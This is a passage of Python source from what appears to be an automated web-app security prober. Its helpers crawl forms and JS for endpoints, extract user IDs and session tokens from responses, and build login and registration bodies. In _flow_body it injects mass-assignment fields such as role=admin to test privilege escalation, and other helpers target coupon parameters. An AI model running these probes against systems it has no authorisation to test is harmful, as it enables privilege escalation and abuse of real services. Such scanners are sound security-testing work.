    def __init__(self) -> None:
        super().__init__()
        self.forms: list[dict] = []
        self.links: list[str] = []
        self._form: dict | None = None

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag == "form":
            self._form = {"action": a.get("action") or "/",
                          "method": (a.get("method") or "GET").upper(),
                          "fields": {}}
            self.forms.append(self._form)
        elif tag in ("input", "select", "textarea") and self._form \
                is not None and a.get("name"):
            self._form["fields"][a["name"]] = a.get("value") or ""
        elif tag == "a" and a.get("href"):
            self.links.append(a["href"])
        elif tag == "script" and a.get("src"):
            self.links.append(a["src"])

    def handle_endtag(self, tag):
        if tag == "form":
            self._form = None


def _discover_from_body(body: str, base_path: str,
                        base_netloc: str = "") -> list[dict]:
    """Endpoints the app itself advertises: HTML forms/links, JS
    fetch/axios URLs, and bare paths in text/JSON."""
    if not body:
        return []
    entries: list[dict] = []
    parser = _FormParser()
    try:
        parser.feed(body)
    except Exception:
        pass
    for form in parser.forms:
        entries.append(_entry_from_form(form))
    candidates = list(parser.links)
    candidates += re.findall(
        r"(?:fetch|axios\.(?:get|post|put|delete)|\$\.(?:get|post))"
        r"\(\s*[\"'`]([^\"'`]+)[\"'`]", body)
    candidates += re.findall(r"[\"'](/api/[A-Za-z0-9._~/-]+)[\"']", body)
    candidates += re.findall(
        r"(?<![\w./-])(/[A-Za-z][A-Za-z0-9._~-]*(?:/[A-Za-z0-9._~-]+)*)",
        body)
    for cand in candidates:
        if not cand or cand.startswith(("#", "mailto:", "javascript:",
                                         "data:", "//")):
            continue
        parts = urlsplit(cand)
        if parts.netloc:  # absolute URL: keep only same-origin paths
            if base_netloc and parts.netloc != base_netloc:
                continue
            cand = parts.path + (f"?{parts.query}" if parts.query else "")
            if not cand.startswith("/"):
                continue
        path = urlsplit(cand).path
        if not path.startswith("/") or path == base_path:
            continue
        if path.lower().endswith(_STATIC_EXT):
            continue
        entries.append(_entry_from_url(cand, "GET"))
    # Dedupe, keep first.
    seen, out = set(), []
    for e in entries:
        key = f"{e['method']} {e['path']} {','.join(sorted(e['params']))}"
        if key not in seen:
            seen.add(key)
            out.append(e)
    return out[:40]


def _json_keys(body: str) -> list[str]:
    try:
        data = json.loads(body)
    except (ValueError, TypeError):
        return []
    keys: list[str] = []

    def walk(obj):
        if isinstance(obj, dict):
            for k, v in obj.items():
                keys.append(str(k))
                walk(v)
        elif isinstance(obj, list):
            for v in obj[:5]:
                walk(v)

    walk(data)
    return keys


def _identity_values(body: str) -> set[str]:
    """Identity-bearing values in a record: id/email/name fields."""
    values: set[str] = set()
    try:
        data = json.loads(body)
    except (ValueError, TypeError):
        data = None

    def walk(obj):
        if isinstance(obj, dict):
            for k, v in obj.items():
                if str(k).lower() in _IDENTITY_KEYS \
                        and isinstance(v, (str, int)):
                    values.add(str(v))
                walk(v)
        elif isinstance(obj, list):
            for v in obj:
                walk(v)

    if data is not None:
        walk(data)
    values.update(_EMAIL_RE.findall(body or ""))
    return {v for v in values if v and v.lower() not in ("null", "none")}


def _identity_id_values(body: str) -> set[str]:
    try:
        data = json.loads(body)
    except (ValueError, TypeError):
        return set()
    out: set[str] = set()

    def walk(obj):
        if isinstance(obj, dict):
            for k, v in obj.items():
                if str(k).lower() in ("id", "user_id", "uid",
                                      "account_id") \
                        and isinstance(v, (str, int)):
                    out.add(str(v))
                walk(v)
        elif isinstance(obj, list):
            for v in obj:
                walk(v)

    walk(data)
    return out


def _extract_token(body: str) -> str | None:
    m = re.search(r"[\"'](?:token|access_token|jwt|session|auth_token)"
                  r"[\"']\s*:\s*[\"']([^\"']+)", body or "")
    return m.group(1) if m else None


def _flow_body(entry: dict, user: str, role: bool) -> str:
    """Register/login body from the discovered form fields."""
    params = entry["params"] or ["user", "pass"]
    body: dict[str, str] = {}
    for p in params:
        low = p.lower()
        if re.search(r"mail", low):
            body[p] = f"{user}@example.com"
        elif re.search(r"pass|pwd", low):
            body[p] = "zd-brain-pass"
        elif re.search(r"user|name|login|account", low):
            body[p] = user
        else:
            body[p] = entry["fields"].get(p) or _sample_value(p)
    if role:
        # The mass-assignment fields a client should not control.
        body.update({"role": "admin", "is_admin": "true",
                     "admin": "true"})
    return urlencode(body)


def _coupon_param(h: Hypothesis) -> str | None:
    for p in h.meta.get("params") or []:
        if re.search(r"code|coupon|voucher|promo|gift", p, re.I):
            return p
    return None


def _parse_llm_suggestions(text) -> list[dict] | None:
    if not text or not isinstance(text, str):
        return None
    m = re.search(r"\[.*\]|\{.*\}", text, re.S)
    if not m:
        return None
    try:
        data = json.loads(m.group(0))
    except ValueError:
        return None
    if isinstance(data, dict):
        data = data.get("suggestions") or [data]
    if not isinstance(data, list):
        return None
    return [d for d in data if isinstance(d, dict)]


def _path_template(path: str) -> str:
    return re.sub(r"/(?:\d+|[0-9a-fA-F-]{36})(?=/|$)", "/{id}", path)


def _sample_value(param: str) -> str:
    p = param.lower()
    if p in ("id", "uid", "user_id") or p.endswith("_id"):
        return "1"
    if re.search(r"step|stage|phase", p):
        return "1"
    if re.search(r"price|amount|total|cost", p):
        return "10"
    if re.search(r"qty|quantity", p):
        return "1"
    if re.search(r"code|coupon|voucher|promo", p):
        return "ZDPROBE"  # generated probe shape, not an app code
    if re.search(r"mail", p):
        return "zdprobe@example.com"
    if re.search(r"pass|pwd", p):
        return "zd-probe-pass"
    if re.search(r"user|name|login", p):
        return "zdprobe"
    return "zdprobe"


def _explore_value(param: str, default: str | None) -> str:
    """Walk-through value: form defaults, except secrets/codes, which
    get fresh probes so exploration never burns a discovered code or
    reuses a real credential shape."""
    if re.search(r"code|coupon|voucher|promo|pass|pwd", param, re.I):
        return _sample_value(param) + uuid.uuid4().hex[:6].upper() \
            if re.search(r"code|coupon|voucher|promo", param, re.I) \
            else _sample_value(param)
    return default or _sample_value(param)


def _with_params(url: str, params: dict) -> str:
    parts = urlsplit(url)
    qs = dict(parse_qsl(parts.query, keep_blank_values=True))
    qs.update(params)
    return urlunsplit(parts._replace(query=urlencode(qs)))


def _body_with(h: Hypothesis, params: dict) -> str:
    base = {p: (h.meta.get("fields") or {}).get(p) or _sample_value(p)
            for p in (h.meta.get("params") or [])}
    base.update(params)
    return urlencode(base)


def _payload_of(url: str, param: str = "") -> str | None:
    qs = dict(parse_qsl(urlsplit(url).query, keep_blank_values=True))
    if param and param in qs:
        return qs[param]
    return next(iter(qs.values()), None)
